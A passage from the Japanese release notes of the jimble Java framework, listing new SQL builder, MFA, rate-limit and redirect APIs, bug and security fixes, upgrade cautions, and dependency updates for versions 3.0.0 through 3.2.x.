| **`SelectBuilder.optimizerHint("MAX_EXECUTION_TIME(1000)")`（MySQL）** | `SELECT` の直後に `/*+ ... */` を書きます。複数回呼ぶと並びます。文字がそのまま SQL に入るので、**利用者の入力を渡さないでください**（`*/`・`/*`・`?`・制御文字・空は `SqlBuildException`）。PostgreSQL は、インデックスのヒントと同じく `DialectException` です。**MariaDB 11.4 はヒントをコメントとして読み飛ばし、効きません**（方言が MySQL と同じなので、組み立てでは断れません）。`copy()` と `SQL.template` で残り、件数の SQL（`rowCountSql`・`countUpTo`）では**外側と内側の両方の `SELECT`** に書きます。MySQL では `MAX_EXECUTION_TIME` は外側でだけ、索引や結合のヒントは表のある内側でだけ効くためです（[SQL DSL](docs/site/ja/sql.md)） |
| **`SQL.sub(副問い合わせ, "別名")`（`FROM` と結合の副問い合わせ）** | 外側の列は `hits.column("n")` で指し、結果は `row.getData("hits")` に入ります。値は書いた順に入り、結果キャッシュは中の表の更新でも消えます。`sql.select_alias = true` でも、中の列には `表__列` の別名を付けません（外側が列の名前で引くため） |
| **`db.countUpTo(ビルダー, 上限)`（上限つきの件数）** | 当たる行が上限に届いたら読むのを止めます。「1000 件以上」が分かれば足りる一覧で、全件を数えずに済みます。ビルダーの条件・結合・`groupBy`・`having` を使い、ビルダーは書き換えません。**`limit` / `offset` / `paging` / `orderBy` とロックは見ません**。ページを引くビルダーをそのまま渡して総件数を数える使い方で、`selectListWithRowCount` の件数と扱いをそろえるためです。`limit` のあとの件数は `SQL.sub` で包んで数えます |
| **`forShare()` / `forShareNoWait()` / `forShareSkipLocked()`（共有ロック）** | 読んだ行が確定まで変わらないことを、読む側どうしを待たせずに確かめます。MySQL / MariaDB には、MariaDB に `FOR SHARE` が無いので `LOCK IN SHARE MODE`（同じ意味）で書きます。`forUpdate` 系と同時に指定すると `SqlBuildException` です。トランザクションの外と `selectCached` 系の扱いは `forUpdate` 系と同じです。**読んだ行を更新するなら `forUpdate` を使ってください**（共有ロックを持つ 2 つのトランザクションが同じ行を更新するとデッドロックになります。[トランザクション](docs/site/ja/transaction.md)） |
| **`Mfa.activeUserIds(ids)`（二要素が有効な人をまとめて調べる）** | 利用者の一覧に「二要素を設定しているか」を出すのに `Mfa.isActive` を1人ずつ呼ぶと、行の数だけ SQL が流れていました。有効な人の ID だけを `Set<Long>` で返します。SQL は1本（1000 人を超えたら 1000 人ごとに1本）で、秘密鍵と回復コードは読みません。答えは1人ずつの `isActive` と同じです。空の一覧なら SQL を流さず、`null` の要素は飛ばし、一覧そのものが `null` なら例外です。種別つきの形（`activeUserIds(realm, ids)`）もあります |
| **`Mfa.check` / `Mfa.tryComplete`（待たせるときに例外を投げない）** | `Mfa.verify` と `Mfa.complete` は、試しすぎると 429 の例外を投げます（`complete` は、途中の人がいないと 401 も）。同じことを `MfaResult` で返す形です。`status()` は `OK` / `WRONG` / `LOCKED`、`tryComplete` だけ `NOT_PENDING` も返し、`LOCKED` のときは `waitSeconds()` で残りの秒数が取れます。`verify` / `complete` はこれを呼んで例外に直すだけになり、数え方も投げる例外も変わりません |
| **`Mfa.enrollmentId` / `Mfa.disableIf`（確かめた設定だけを外す）** | `Mfa.disable` はその時点の設定を無条件に消すので、管理者が「外す」を確定してから消えるまでの間に本人が設定し直すと、新しい設定まで消えていました。`enrollmentId` で取った目印を `disableIf` に渡すと、設定が変わっていれば何も消さずに `false` を返します（ロックアウトの記録も残します）。登録し直しを始めただけでも目印は変わります。**表に列は足していません。**目印は保存してある暗号文（暗号化のたびに乱数が混ざる）から作るので、上げる前の登録にもそのまま使え、3.2.0 以前と同時に動いていても、どちらの版で設定し直されたかを問わず見分けます |
| **`RateLimits.tryConsume`（数えるだけで、応答に触らない流量制限）** | `RateLimits.apply` は、数えるとヘッダを付け、超えると本文の無い 429 を送ります。自前の画面を出す・一部だけ省いて 200 で返す・残りの回数を見せない、という場面では `RateLimits.store().consume(...)` を直に呼ぶしかなく、設定のオフ・除外・置き場が落ちたとき・枠の分け方を書き直す必要がありました。`tryConsume(context, 宣言)` は `apply` と同じ数え方で `RateLimitResult` だけを返します（同じ宣言なら同じ枠）。MQ・バッチ用に、鍵を直に渡す `tryConsume(鍵, 回数, 時間)` もあります。`apply` はこれを使う形になり、応答は変わりません |
| **`RateLimitResult.retryAfterSeconds()` / `counted()`** | 待つ秒数（切り上げ済み。`Retry-After` にそのまま書けます）と、数えたかどうかです。オフ・除外・鍵が空・置き場が使えないときは、許可で `counted()` が `false` になります。 |
| **`Response.redirect(url, code)`（リダイレクトの状態コードを選ぶ）** | 301・302・303・307・308 を選べます。ほかは `IllegalArgumentException` です。`redirect(url)` は 302 のままで、先に決めたヘッダは残り、アクセスログにも返した番号が出ます。**301 / 308 にも既定の `Cache-Control: no-store` が付く**ので、ブラウザに覚えさせるときは自分で決めてください。自分自身への転送はどの番号でも止めます。307 / 308 は POST のまま戻ってきて回るので、GET / HEAD 以外でも止めます（[リクエストとレスポンス](docs/site/ja/request-response.md)） |
| **`ResponseSink.redirect(url, statusCode)`** | 既定の実装があるので、`ResponseSink` を自分で実装しているテストはそのままコンパイルできます。302 のときは、これまでどおり `redirect(url)` を呼びます |

### 直したこと

| | |
|---|---|
| **`列.exists(...)` が壊れた SQL になっていました** | 左辺の列を残したまま `EXISTS` を右に付けていました。左辺を黙って捨てて正しい SQL にする案は採りませんでした。`Post.id.exists(...)` は「`Post.id` で結びついた副問い合わせ」に見えますが、`EXISTS` に列を渡す場所は無く、捨てると**結びつきの無い `EXISTS`**（中に 1 行でもあれば全部の行が当たる）が例外なく動いてしまうためです。非推奨（`[removal]`）にし、`Dsl.exists` を案内する例外にします |
| **SQL 結果キャッシュが、副問い合わせの中の表だけを書き換えたときに消えませんでした** | `in(副問い合わせ)` / `not_in(副問い合わせ)` / `EXISTS` の中の表が、キャッシュの依存に入っていませんでした。その表だけを更新すると、`sql_cache.ttl` が切れるまで古い結果が返っていました（`in(副問い合わせ)` は前の版からです）。副問い合わせを書き出すときに中の表（入れ子の中も）を拾い、その表への更新でも消します。`new FreeSQL(...)` の文字列の中の表は拾えません（[キャッシュ](docs/site/ja/cache.md) に書きました） |

### 変えたこと

| | |
|---|---|
| **`redirect(url)` のあとに `code(...)` を呼んだときの、アクセスログの番号** | 返すのは前から 302 でしたが、ログには `code(...)` の番号が出ていました。返した番号を出します |
| **AI 向けの skill `jimble-web-response` に、`redirect(url, code)` を書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **`Mfa.enroll` が行に触る順番を変えました** | 設定の行を先に、回復コードをあとにしました。結果は変わりません。前の順番のままだと、`Mfa.disableIf` と同時に走ったときにデッドロックになります。3.2.0 以前と同時に動いている間は、前の版の `enroll` と新しい版の `disableIf` が同じ人に重なると、片方が例外になることがあります（トランザクションごと巻き戻るので、設定と回復コードの片方だけが残ることはありません。やり直せば通ります） |
| **AI 向けの skill `jimble-web-server` に、`RateLimits.tryConsume` を書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill `jimble-web-auth-methods` に、上の `Mfa` のメソッドを書きました** | 8 KB の上限に収めるため、古い版の経緯の説明を縮めました。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill `jimble-db-template` を足しました（`jimble-db-select` から分けました）** | `jimble-db-select` が 1 つ 8 KB の上限に近づいたので、`SQL.template` の節を分けました。書いてあった決まりは消していません。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |
| **AI 向けの skill `jimble-web-response` に、`SpaRouter.notFoundUnder` を書きました** | 上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください |

### 依存

| | |
|---|---|
| **logback 1.6.8 → 1.6.10** | 変更のほとんどは `KryoEncoder` / `KryoDecoder`（ログを Kryo の形で書く・読む部品）で、jimble は使っていません。自分で使っているアプリは、読む側を書く側より先か同時に上げてください（1.6.9 から書く形が変わり、1.6.8 までの `KryoDecoder` では読めません。1.6.10 の `KryoDecoder` は、1.6.8 までに書いたものを既定では読みません） |
| **OpenTelemetry 1.69.0 → 1.69.1（jimble-otel）** | メトリクスの記録と設定の読み込みの直しです。jimble の使い方（スパンを作って OTLP で送る）は変わりません |

---

## 3.2.0（2026-12-19）

### 上げる前に見るところ

| | |
|---|---|
| **`Data` の getter が、1つの値だけのリストをその値として読むようになりました** | `bodyQuery()` / `bodyForm()` の値は1つでもリストで届きます（`?page=5` は `["5"]`）。`getString` は前から先頭の値を返していましたが、`getInt` / `getLong` / `getDouble` / `getBigDecimal` / `getBoolean` / `getDate` / `getEnum` などは `DataConversionException` を投げ、**`bodyQuery().getInt("page")` が普通の値でも 500 になっていました**。いまは中身が文字・数・真偽の1つだけのリストを、その値として読みます。2つ以上・空・入れ物の入ったリストは、これまでどおりです（数として読めば例外）。**`getString(キー, 既定)` は `[""]`（`?e=`）で既定を返します**（これまでは `""`）。`bodyAll()` の値（1つなら文字）は変わりません |
| **バッチ管理画面の一覧 API（`/api/history`・`/api/master`）がカーソル型になりました** | 画面だけを使っているなら手当ては要りません。スクリプトから叩いているなら、`page` は読まれず、応答に `paging`（総件数・ページ数）が無くなります。応答の `next` / `previous` を次の要求の `after` / `before` に渡してください。`per` は 1〜100（省くと 20）で、外れると 400 になります（これまでは `paging.max_per` まで黙って丸めていました） |

### 足したこと

| | |
|---|---|
| **`ValidationRule.single()`（値は1つだけ）** | 規則はリストの要素を1つずつ見るので、`?age=5&age=6` は `integer()` を通り、そのあとの `getInt("age")` が `DataConversionException`（500）になっていました。`single()` を積むと、2つ以上の値と入れ子を 422（種別 `ValidationErrorType.Single`、文言「値は1つだけ指定してください」）で落とします。1つの値だけのリストと、空・送られない値は通します（必須にはしません） |

### 変えたこと

| | |
|---|---|
| **バッチ管理画面のページングをカーソル型にしました** | 履歴は `id` の新しい順、バッチはクラス名の順に、前のページの最後の行より後ろを引きます。LIMIT / OFFSET では履歴が溜まるほど後ろのページが遅くなり、件数を数える SQL も毎回全件を読んでいました。また、開いている間にバッチが動くと「次へ」で同じ行が二度出ていました。ページ番号・「最後」・総件数は出なくなります。`paging.cursor_secret` は要りません（カーソルは署名しないキーの値です。Basic 認証の内側で、見えるのはもともと見られる行だけのため） |
| **バッチ管理画面のバッチ一覧が 100 件で切れていたのを直しました** | 画面は 100 件だけ読んでいたので、101 個目からのバッチは出ませんでした。カーソルで最後まで読みます |
| **AI 向けの skill `jimble-web-validation` を足し（`jimble-web-input` から分けました）、クエリとフォームの値の型を書きました** | `jimble-web-input` に「クエリとフォームの値の型」の節を足しました。`bodyQuery()` / `bodyForm()` の値は1つでもリストで、キーは送られたまま（`a[]`・`b[0]`）。`bodyAll()` だけが1つの値を取り出し、入れ子に組みます。同じ名前が2つ以上なら `getString` は黙って先頭を返し、`getInt` などは例外です。`get(...)` で受けて `instanceof String` で確かめると、普通の値まで誤りになることも書きました。8 KB の上限に収めるため、検査（`ValidationRules`）の節を `jimble-web-validation` に分けました（書いてあった決まりは消していません）。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください（jimble が置いたままの `jimble-web-input` は入れ替わり、`jimble-web-validation` が足されます）。サイトの [リクエストとレスポンス](https://jimble.io/ja/request-response.md) と [検証](https://jimble.io/ja/validation.md) にも同じことを書きました |
| **AI 向けの skill `jimble-batch-chunk` を足しました（`jimble-batch-write` から分けました）** | `jimble-batch-write` が 1 つ 8 KB の上限に近づいたので、チャンク処理（`AbstractChunkBatch`・`KeyPagingReader`・店の DB ごとに回す）の節を分けました。書いてあった決まりは消していません。上げたら `./gradlew jimbleSkills` を流し、`.claude/skills/` と `.claude/jimble-skills.properties` をコミットしてください（jimble が置いたままの `jimble-batch-write` は入れ替わり、`jimble-batch-chunk` が足されます） |
| **skill の記述をいまのコードに合わせました** | `jimble-upgrade` に 3.1.1 で要る手当て（`batch_master` の列 `status_before_nothing`・無効にしていたバッチも `enable` に戻る）を足しました。`jimble-batch-write` の「前の状態が分からない行」の範囲と、`jimble-db-migration` の `Migration.install()` が `false` を返す条件（`migrate_on_startup = true` のデータソースがあれば `true`）を直しました |

### 依存

| | |
|---|---|
| **Helidon 4.5.7 → 4.5.8（jimble-web）** | jimble-web が使う HTTP サーバーです（webserver・websocket・multipart・gzip・logging-jul）。jimble の設定と既定は変わりません。jimble に関わりうる Helidon の変更は次のとおりです（jimble の本文の上限・413・multipart・圧縮のテストは、4.5.8 でも同じ結果です）。<br>・大きさを名乗らない（chunked）HTTP/1 の本文を、届いた分から渡すようになりました<br>・`Content-Encoding` で圧縮した本文が壊れているとき、Helidon が 400 にするようになりました<br>・HTTP/2 のリクエストのヘッダは、既定で 1,024 項目までです（`helidon-webserver-http2` を足しているアプリだけ。**足した `helidon-webserver-http2` の版も 4.5.8 にそろえてください**。合っていないと起動で `IllegalStateException` になります）<br>Helidon の OIDC・HTTP Digest 認証・静的ファイルのハンドラ・GraphQL の変更は、jimble が使っていないので届きません（jimble の `Oidc` は自前です）。詳しくは [Helidon 4.5.8 の CHANGELOG](https://github.com/helidon-io/helidon/blob/4.5.8/CHANGELOG.md) |
| **Tika 4.2.0 → 4.3.0（jimble-util）** | jimble が使う文字コードと種類の判定（tika-core・テキストの部品）です。jimble のテストはこの版で通っています |
| **Redisson 4.8.0 → 4.9.0（jimble-db）** | Redis につなぐところ（ロック・キャッシュ・SQL 結果キャッシュ・セッション・流量制限）に使います。jimble の Redis の設定は変わりません |
| **OpenTelemetry 1.68.0 → 1.69.0（jimble-otel）** | jimble の使い方（スパンを作って OTLP で送る）は変わりません |
| **Gradle 9.9.3 → 9.9.4** | jimble 自身のビルドだけに使うもので、使う側には届きません |

---

## 3.1.1（2026-12-09）

### 上げる前に見るところ

| | |
|---|---|
| **今 `nothing` になっている行は、上げて起動すれば戻ります（SQL は要りません）** | 上げた版で `BatchTables.install` と `BatchRegistry.sync` が走ると、登録されているバッチの `nothing` の行は `enable` に戻り、クラス名ごとに WARN「nothing になっていたバッチを enable に戻しました（前の状態が分からないため…）」が出ます。3.1.0 までは前の状態を残していないので、**`nothing` になる前に無効にしていたバッチも `enable` に戻ります**。WARN に出たバッチのうち止めておきたいものは、バッチ管理の画面で無効にし直してください。登録から消えたバッチの行は `nothing` のままです |
| **`batch_master` に列 `status_before_nothing` が足されます** | `BatchTables.install` が起動時に既存の表にも足します（`varchar(200) null`）。マイグレーションを書く必要はありません。`install` を呼ばずに表を自分で作っているなら、この列を足してください（`sync` が SQL エラーで起動を止めます）。バッチ管理の画面（jimble-batch-manager）の有効・無効の切り替えもこの列を書くので、画面だけを先に上げる場合も、表に列があることを確かめてください |
| **新旧の版が同時に動くリリースでは、古い版が 3.1.0 以前でも戻ります** | 古い版の jimble はこの列を書かずに `nothing` にしますが、新しい版の `sync` と画面の切り替えが前もって書いた状態に戻します。新しい版が一度も起動していない行だけは前の状態が分からず、`enable` に戻ります |

### 直したこと

| | |
|---|---|
| **古い版の起動で `nothing` になったバッチが、登録した版を起動し直しても `nothing` のままでした** | `BatchRegistry.sync` は登録に無い行を `nothing` にしますが、upsert は `status` を書かないので、一度 `nothing` になった行は戻りませんでした。新しい版（バッチ X を登録）→ 古い版（X を登録していない）→ 新しい版、の順に同じ DB で起動すると（新旧の版が同時に動くリリース・版を戻したとき・古いブランチを検証の環境に出したとき）、X は黙って止まり、バッチ管理の画面からも消えていました。`sync` は登録されているバッチの `nothing` の行を、`nothing` にする前の状態（`enable` か `disable`）に戻します。無効にしていたバッチは無効のまま戻ります。`enable` と `disable` の行の `status` はこれまでどおり変えません。いつも `enable` に戻す・いつも `disable` に戻す案を採らなかった理由は [バッチ](docs/site/ja/batch.md) に書きました |

### 依存

| | |
|---|---|
| **PostgreSQL JDBC ドライバ 42.7.14 → 42.7.15** | jimble-db が実行時に使います。jimble の DB の設定は変わりません |
| **commonmark 0.32.0 → 0.33.0・Gradle 9.9.2 → 9.9.3** | ドキュメントの生成と jimble 自身のビルドだけに使うもので、使う側には届きません |

---

## 3.1.0（2026-12-04）

### 足したこと

| | |
|---|---|
| **キーセット（カーソル）方式のページングを足しました** | `db.selectKeyset(builder, Keyset.of(Post.created_at.desc(), Post.id.desc()), cursor, per)` で 1 ページ引きます。`LIMIT / OFFSET` は後ろのページほど読み飛ばす行が増えて遅くなりますが、こちらは前のページの最後の行のキーより後ろを WHERE で引くので、並びのインデックスがあれば何ページ目でも同じ速さです。結果の `KeysetPage` は `list()`・`hasNext()`・`nextCursor()`・`hasPrevious()`・`previousCursor()`・`invalidCursor()` を持ち、`context.response().put("page", page)` でそのまま JSON になります。次があるかは 1 件多く引いて確かめるので、件数の SQL は投げません（総件数とページ番号はありません）。前へ戻るときは並びを逆にして引き、画面の順に戻します |
| **カーソルには署名が要ります（`paging.cursor_secret`）** | カーソルはキーの値に HMAC-SHA256 で署名した、URL にそのまま載る文字列です。署名は並びにも結びつくので、別の一覧のカーソルは通りません。書き換えられた・別の並びの・外した古い鍵のカーソルは例外にせず 1 ページ目を返し、`invalidCursor()` が `true` になります。鍵の入れ替えには `paging.cursor_previous_secrets` を使います。鍵が無いまま `selectKeyset` を呼ぶと `IllegalStateException` です。中身は暗号化しないので、キーの値はカーソルから読めます |
| **キーの決まりを確かめます** | キーにメインテーブルの主キーが無い、NULL になれる列がある、ビルダーに `orderBy` / `limit` / `offset` / `paging` がある、のどれも `SqlBuildException` です（境目で行がこぼれる・NULL の行が抜け落ちる・並びが二重になるのを防ぐため） |

---

## 3.0.4（2026-12-03）

### 上げる前に見るところ

| | |
|---|---|
| **JSON・フォーム・文字列の本文が、3.0.2 までと同じく `server.max_request_size` まで読めるように戻りました** | 3.0.3 では、メモリに読み込む本文は `max_request_size` に関わらず 1 MiB で 413 になっていました（下の「直したこと」）。3.0.3 に上げたあと、これを避けるために本文を小さく分けて送る・`bodyStream()` で読む、などに変えていたなら、元に戻せます。`max_request_size` を 1 MiB より大きくしているアプリは、**1 件の本文をメモリに読み込む大きさの上限も、`max_request_size` まで上がります**（3.0.2 までと同じ）。メモリが気になるなら `max_request_size` を下げてください |
| **HTTP/2 を使うアプリ（`helidon-webserver-http2` を足しているアプリ）も同じです** | jimble は HTTP/2 のモジュールに依存していませんが、アプリが足したときも HTTP/2 の設定に同じ上限を渡します。足した `helidon-webserver-http2` の版が jimble の Helidon（4.5.7）と合っていないと、起動で `IllegalStateException` になります |

### 直したこと

| | |
|---|---|
| **3.0.3 で、1 MiB を超える JSON・フォーム・文字列の本文が、`server.max_request_size` より手前で 413 になっていました** | Helidon 4.5.7 で、メモリに読み込む本文（文字列・`byte[]`・JSON・フォーム）の上限 `max-buffered-entity-size`（既定 1 MiB）が増えました。jimble は `max_request_size` を Helidon の `maxPayloadSize` に渡していましたが、この新しい上限には何も渡していなかったので、`max_request_size = 100MiB` としていても、`bodyJson()`・`bodyAll()`・`bodyForm()`・`bodyText()` は 1 MiB を超えた所で 413 になっていました（大きさを名乗らない chunked の本文も同じ）。この上限に `max_request_size` と同じ値を渡します。Helidon はこの上限を `ListenerConfig` ではなくプロトコルごとの設定（HTTP/1 は `Http1Config`、HTTP/2 は `Http2Config`）で見るので、両方に渡します。`max_request_size` を超える本文は、これまでどおり 413 です。multipart のファイルと項目は流して読むので、3.0.3 でもこの上限には当たっていませんでした |
| **3.0.3 で、上の 413 の例外の文言が「アップロードできる部分（項目とファイル）は 1000 個までです」になっていました** | Helidon は部分の数の超過とメモリに読み込む本文の超過に同じ例外（413）を使うので、jimble が部分の数の超過と取り違えていました。部分の数の超過のときだけその文言にし、ほかは「リクエストのサイズが上限（N バイト）を超えています」にします。ステータス（413）は変わりません |

---

## 3.0.3（2026-12-03）

### 上げる前に見るところ

| | |
|---|---|
| **生成コードの `setUpdateSqlData` が、要求の作成・更新・削除の日時（`created_at`・`updated_at`・`deleted_at`）を書かなくなりました** | 登録の `setInsertSqlData` はもともとこの 3 列を外していましたが、更新の `setUpdateSqlData` は外していませんでした。**更新で要求の本文から日時の列を書いていたアプリは、上げると書かれなくなります**（例外もログも出ません）。論理削除（`deleted_at`）や日時の書き込みを `setUpdateSqlData` に渡す要求に頼っていたなら、`builder.set(Post.deleted_at, Dsl.now())` のように明示して入れてください。`builder.set` で入れた値は、`setUpdateSqlData` の前に呼んでも後に呼んでもそのまま残ります。生成し直す必要はありません（直したのは生成コードが呼ぶ `AbstractTableData` です） |

### 直したこと

| | |
|---|---|
| **生成コードの `setUpdateSqlData` に要求の本文を渡すと、本文に日時の列を入れるだけで、その行の作成・更新・削除の日時を好きな値に書き換えられました** | `setUpdateSqlData(builder, req)` は主キーと `excludeColumns` で渡した列だけを外し、`created_at`・`updated_at`・`deleted_at` は要求にあれば SET に入れていました。外から来た本文をそのまま渡すと、`deleted_at` を入れるだけでアプリの削除の手続きを通らずに論理削除でき、`created_at`・`updated_at` も書き換えられました。登録（`setInsertSqlData`）と同じく、この 3 列は要求に入っていても入れません。`excludeColumns` はこれまでどおり効きます |

### 依存

| | |
|---|---|
| **Helidon 4.5.6 → 4.5.7（jimble-web）** | jimble-web が使う HTTP サーバーです（webserver・websocket・multipart・gzip・logging-jul）。**4.5.7 で、メモリに読み込む本文（文字列・`byte[]`・JSON・フォーム）の上限 `max-buffered-entity-size`（既定 1 MiB）が増えました。3.0.3 はこれを `server.max_request_size` にそろえておらず、1 MiB を超える JSON・フォーム・文字列の本文が 413 になります（3.0.4 で直しました）。** ほかの設定の既定は変わっていません。詳しくは [Helidon 4.5.7 の CHANGELOG](https://github.com/helidon-io/helidon/blob/4.5.7/CHANGELOG.md) |
| **logback 1.6.6 → 1.6.8** | logback の `JsonEncoder` の出力の形が変わりましたが、jimble の JSON のログ（`io.jimble.util.log.encoder.LogbackJsonEncoder`）は自前の encoder なので出力は変わりません。アプリの `logback.xml` で logback の `ch.qos.logback.classic.encoder.JsonEncoder` を使っているなら、null が `"null"` ではなく `null`、数と真偽値の引数が JSON の数と真偽値で出るようになります。`<propertiesConfigurator>` の `scan` が上の `<configuration>` の `scan` より優先されるようになりました |
| **Agroal 3.2.1 → 3.3（jimble-db）** | DB の接続プールです。作りかけの接続を待つあいだに CPU を回し続けない・古くなったプールを見つけたときの接続の作り直しに上限を付ける、などの直しが入っています。jimble の DB の設定は変わりません |
| **FastCSV 4.4.0 → 4.4.1（jimble-util）** | 例外のメッセージの制御文字をエスケープする・閉じていない引用の最後のエスケープの引用符を落とさない、の直しです |
| **Gradle 9.9.0 → 9.9.2・actions/setup-java 6.2.0 → 6.3.0** | jimble 自身のビルドだけに使うもので、使う側には届きません |

---

## 3.0.2（2026-11-15）

### 足したこと

| | |
|---|---|
| **template で LIMIT / OFFSET の値を差し替えられるようにしました** | `SelectBuilder.limit(TemplateParam)`・`offset(TemplateParam)` を足しました。`SQL.template(SQL.select()...limit(Dsl.param("per")).offset(Dsl.param("skip")))` と書き、`bind("per", 20, "skip", 40)` で値を入れます。3.0.1 までは LIMIT / OFFSET が template を作ったときの値のまま決まっていたので、ページングする一覧を template にできませんでした。出る SQL（`LIMIT ? OFFSET ?`）とパラメータ（`Long`）は、ビルダーに数を入れたときと同じです。`bind` には 0 以上の整数を渡します（負の数・小数・文字列・`null` は `SqlBuildException`）。`limit(long)`・`offset(long)` はそのまま動き、あとから呼ぶと印は外れます |

---

## 3.0.1（2026-11-15）

### 上げる前に見るところ

| | |
|---|---|
| **DDL はアプリのマイグレーションで流してください。アプリの外で流したら、アプリを起動し直してください** | 3.0.0 から、ビルダーと template の結果は列の読み方を SQL ごとに覚えています。3.0.0 は使う前に毎回全部の列の JDBC の型を聞いて確かめていましたが、3.0.1 ではそれをやめ、**列の数と位置ごとのキーが同じなら、覚えた読み方をそのまま使います**。覚えた読み方は、マイグレーション（`Migration.install`・`CodeMigration.execute`）を当てたとき（途中で失敗したときも）と `DBUtil.load` のときに全部忘れます。**マイグレーションを通さずに列の型を変えると、起動し直すまで古い読み方のまま**で、読めない値はその行が `null` になります（ログに出ます） |

### 速くしたこと

| | |
|---|---|
| **SQL の組み立ての CPU を、3.0.0 で増えた分だけ戻しました** | 3.0.0 で `SelectBuilder.sql()` に足した、位置ごとの結果のキーを毎回新しいリストに写す処理と、SELECT 句の値の有無を確かめるためにリストを作る処理をなくしました。1 表の全列なら、表が覚えた変えられない一覧をそのまま使います。3.0.0 では、別名を外して SQL が短くなった分をこの処理が食っていて、組み立ての時間は 2.7.19 から減っていませんでした（主キー 1 行で 151ns → 196ns）。公開版 3.0.0 と同じ回で比べて、主キー 1 行の全列 SELECT は 260ns → 217ns、2 表 JOIN は 881ns → 642ns、130 列の 3 表 JOIN は 1,459ns → 1,029ns です（`benchmarks/sql-cpu` の `BuildBench`。手元の揺れが大きいので比で見てください）。出る SQL・結果のキー・パラメータは変わりません。あわせて `Table.selectAllSql(SqlWriter, boolean)`（書いた列の結果のキーを返す）と `Table.selectAllHasParameters()` を足しました |
| **覚えた結果の列の読み方を使う前に、列の型を聞かなくしました** | 3.0.0 は実行のたびに全部の列の JDBC の型をドライバに聞いていました（覚えない結果では 2 回）。上の「上げる前に見るところ」の前提で、聞かずに使います |
| **結果の Data を列で読む CPU を減らしました** | `row.getLong(Product.id)` のように列で読むと、表の Data を取るのに同じキーをハッシュで 3 回引き、列の値でもう 1〜2 回引いていました。`getTableData`・`getData` を 1 回の引きで済ませます。12 列の行から列で 12 個読むと 160ns → 102ns、`getData(表)` で表の Data を取ってから読むと 96ns → 63ns です（`benchmarks/sql-cpu` の `DataReadBench`）。返る値は変わりません |

---

## 3.0.0（2026-11-14）

**SQL の組み立てと結果の読み取りの CPU を減らした版です。**ビルダーの SELECT 句から `AS 表__列` の別名をなくし、結果は位置で表名の入れ子にします。形の決まった SELECT を一度だけ組み立てて値だけ差し替える `SQL.template` を足し、結果の列の読み方を 1 回だけ決めて覚え、SQL 結果キャッシュ・ロック・流量制限のハッシュを SipHash から XXH3 にしました。`db.select(builder)` などの結果の形（表名で入れ子にした `Data`）は変わりません。
上げる前に見るところは 3 つです。`builder.sql()` の文字列を自分で投げるコードは結果が平らになります。2.7.19 以前と同時に動かせません（全台を止めて上げる）。`DBLock.create` を呼び直してください。

### 上げる前に見るところ

| | |
|---|---|
| **ビルダーが書く SQL から、列の `AS 表__列` がなくなりました** | 全列の SELECT は `` `t`.`c` AS `t__c` `` が `` `t`.`c` `` に、`select(列)` で名指しした列も同じく別名なしになります（`IN` の中のサブクエリも）。`.as("x")` で別名を付けた式は、これまでどおり `AS x` が付きます。**ビルダーのまま DB に渡す使い方（`db.select(builder)`・`selectList`・`selectCached`・`selectListWithFetcher(fetcher, builder)`・`selectListWithRowCount` など）は、結果の形が変わりません**（ビルダーが書いた位置ごとのキーで入れ子にします）。**変わるのは、`builder.sql()` の文字列を自分で使うコードです。**<br>・`db.select(builder.sql(), builder.params())` のように**文字列で投げると、結果が表名で入れ子にならず平らになり、結合で同じ名前の列（`id` など）は後ろの列だけが残ります**（例外もログも出ません）。ビルダーのまま渡すか、設定 `sql.select_alias = true` で 2.x と同じ SQL に戻してください<br>・`builder.sql()` を外側の SQL で包んで `x.表__列` を参照しているコードも、同じく `sql.select_alias = true` が要ります<br>・出る SQL が変わるので、SQL 結果キャッシュのキーも変わります（上げた日に 1 回外れます）。ログに出る SQL の見た目も変わります |
| **結果の列の読み方を、データソースと SQL ごとに覚えるようになりました** | ビルダーと template の結果は、1 回読んだ列の読み方（列の名前・型）を覚え、2 回目からはドライバに聞きません（文字列の SQL は、これまでどおり毎回聞きます）。覚えた読み方は、列の数・位置ごとのキー・列ごとの JDBC の型が一致するときだけ使います（実行中の DDL で `INT` を `BIGINT` にした、などは読み直します）。**SELECT 句に値（`?`）を含む結果は覚えません**（`SELECT ? AS v` は値で列の型が変わるため）。**JDBC の型が同じまま型名だけが変わる DDL（MySQL の `TEXT` を `JSON` にする、など）は、`DBUtil.load` で読み直すまで古い読み方のまま**になります（起動し直すか `DBUtil.load` を呼んでください）。データソースごとに 4,096 件までで、超えたらそのデータソースの分を忘れて覚え直します |
| **ロック・SQL 結果キャッシュ・流量制限のキーに使うハッシュを、SipHash から XXH3 に替えました。2.7.19 以前と 3.0.0 を同時に動かさないでください** | DB や Redis に入るハッシュの値が変わります（`db_lock`・`redis_lock` のキー、SQL 結果キャッシュのキーとタグ、流量制限の行）。**ローリングで上げて新旧の版が並ぶと**、`DBLock` は同じロックを別の行で取り合うので**排他が効かず**（マイグレーションの 1 台だけ当てる仕組みも `DBLock` なので同じ）、DB の置き場の SQL 結果キャッシュは新しい版の書き込みで古い版の行が消えず、流量制限（DB の置き場）は数えが分かれて緩みます（`RedisLock` の排他そのものと、Redis の置き場のキャッシュのタグは元の文字列のままなので、版をまたいでも効きます）。**全台を止めてから上げてください。**上げたあとにすること・起きることは次のとおりです。<br>・**`DBLock`：2.7.19 以前に `DBLock.create` で作った行は使われません。**上げたら `DBLock.create(db, キー)` を呼び直してください。起動のたびに `create` を呼ぶ書き方なら、何もしなくて済みます（呼ばないまま `DBLock.lock` すると「ロックキーがありません」の `IllegalStateException`）。jimble 自身が使う行（マイグレーション・コードのマイグレーション・バッチの実行）は、使う前に `create` しているので作り直されます。古い行は使われずに残るだけで、全台を止めている間なら `DELETE FROM db_lock` で消してから起動しても構いません<br>・**`RedisLock`：**`redis_lock` の「使用中」の印は新しいキーで付け直すので、**上げる前に落ちて残った印は見なくなります**（その鍵の次の `tryLock` が `Inconsistency` を返さなくなる）。上げる前に落ちたものがあれば、先に片付けてください。古い行は全台を止めている間なら `DELETE FROM redis_lock` 